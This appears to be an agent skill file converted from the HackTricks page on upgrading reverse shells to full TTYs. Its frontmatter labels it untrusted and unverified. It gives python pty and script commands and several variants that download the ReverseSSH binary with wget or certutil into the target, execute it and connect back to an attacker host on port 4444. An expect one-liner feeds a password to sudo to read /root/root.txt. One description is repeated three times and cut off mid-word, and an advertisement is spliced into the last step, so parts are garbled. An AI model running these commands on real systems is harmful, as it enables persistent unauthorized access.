---
id: challenge-full-ttys-07ebb3
name: Full TTYs
description: Note that the shell you set in the SHELL variable must be listed inside _/etc/shells_ or The value for the SHELL variable was not found in the /etc/shells file This incident has been reported. Also, note that the next snippets only work in bash. If you're in a zsh, change to a bash before obtaining the shell by running bash.
category: misc
triggers: [full ttys, general, unknown, full, ttys]
tools: [nmap, wget, netcat, socat, python, file]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-c355d5768f07
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Full TTYs

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-c355d5768f07.json` (`TECH-1296094B863D72B6`)
**Source validation:** `imported`

## When to use

- Full TTYs
- general
- Unknown

## Steps

### 1. Python

{% code overflow="wrap" %} {% hint style="info" %} You can get the number of rows and columns executing stty -a {% endhint %}

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'

(inside the nc session) CTRL+Z;stty raw -echo; fg; ls; export SHELL=/bin/bash; export TERM=screen; stty rows 38 columns 116; reset;
```

### 2. script

{% code overflow="wrap" %}

```bash
script /dev/null -qc /bin/bash #/dev/null is to not store anything
(inside the nc session) CTRL+Z;stty raw -echo; fg; ls; export SHELL=/bin/bash; export TERM=screen; stty rows 38 columns 116; reset;
```

### 3. ReverseSSH

A convenient way for interactive shell access, as well as file transfers and port forwarding, is dropping the statically-linked ssh server ReverseSSH onto the target. Below is an example for x86 with upx-compressed binaries. For other binaries, check releases page. 1. Prepare locally to catch the ssh port forwarding request: {% code overflow="wrap" %} (2a) Linux target: {% code overflow="wrap" %} (2b) Windows 10 target (for earlier versions, check project readme): {% code overflow="wrap" %} If t

```bash
# Drop it via your preferred way, e.g.
wget -q https://github.com/Fahrj/reverse-ssh/releases/latest/download/upx_reverse-sshx86 -O /dev/shm/reverse-ssh && chmod +x /dev/shm/reverse-ssh

/dev/shm/reverse-ssh -v -l -p 4444
```

### 4. ReverseSSH (command 2)

A convenient way for interactive shell access, as well as file transfers and port forwarding, is dropping the statically-linked ssh server ReverseSSH onto the target. Below is an example for x86 with upx-compressed binaries. For other binaries, check releases page. 1. Prepare locally to catch the ssh port forwarding request: {% code overflow="wrap" %} (2a) Linux target: {% code overflow="wrap" %} (2b) Windows 10 target (for earlier versions, check project readme): {% code overflow="wrap" %} If t

```bash
# Drop it via your preferred way, e.g.
wget -q https://github.com/Fahrj/reverse-ssh/releases/latest/download/upx_reverse-sshx86 -O /dev/shm/reverse-ssh && chmod +x /dev/shm/reverse-ssh

/dev/shm/reverse-ssh -p 4444 kali@{target_ip}
```

### 5. ReverseSSH (command 3)

A convenient way for interactive shell access, as well as file transfers and port forwarding, is dropping the statically-linked ssh server ReverseSSH onto the target. Below is an example for x86 with upx-compressed binaries. For other binaries, check releases page. 1. Prepare locally to catch the ssh port forwarding request: {% code overflow="wrap" %} (2a) Linux target: {% code overflow="wrap" %} (2b) Windows 10 target (for earlier versions, check project readme): {% code overflow="wrap" %} If t

```bash
# Drop it via your preferred way, e.g.
certutil.exe -f -urlcache https://github.com/Fahrj/reverse-ssh/releases/latest/download/upx_reverse-sshx86.exe reverse-ssh.exe

reverse-ssh.exe -p 4444 kali@{target_ip}
```

### 6. No TTY

If for some reason you cannot obtain a full TTY you still can interact with programs that expect user input. In the following example, the password is passed to sudo to read a file: Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of

```bash
expect -c 'spawn sudo -S cat "/root/root.txt";expect "*password*";send "";send "\r\n";interact'
```

## Placeholders to review

`CTRL`, `SHELL`, `TERM`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
